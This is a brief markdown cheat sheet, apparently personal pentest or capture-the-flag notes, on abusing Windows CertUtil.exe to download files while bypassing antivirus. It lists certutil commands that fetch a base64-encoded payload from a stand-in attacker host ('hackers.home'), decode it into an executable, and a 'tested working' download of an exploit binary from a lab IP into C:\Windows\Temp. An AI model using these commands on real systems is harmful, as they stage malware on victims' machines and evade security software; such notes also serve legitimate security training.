## Goals
CertUtil.exe Could Allow Attackers To Download Malware While Bypassing AV
* https://www.bleepingcomputer.com/news/security/certutilexe-could-allow-attackers-to-download-malware-while-bypassing-av/

## Sample usage
To download a file using CertUtil.exe
* `certutil.exe -urlcache -split -f URL output.file`

To download an already base64-encoded file using CertUtil.exe (to avoid AV)
* How to encode a file first? cat then | base64?
* Download `certutil.exe -urlcache -split -f https://hackers.home/badcontent.txt bad.txt`
* Decode `certutil.exe -decode bad.txt bad.exe`
* Tested working: `certutil.exe -urlcache -split -f http://10.10.14.9/Chimichurri.exe C:\Windows\Temp\Chimichurri.exe`
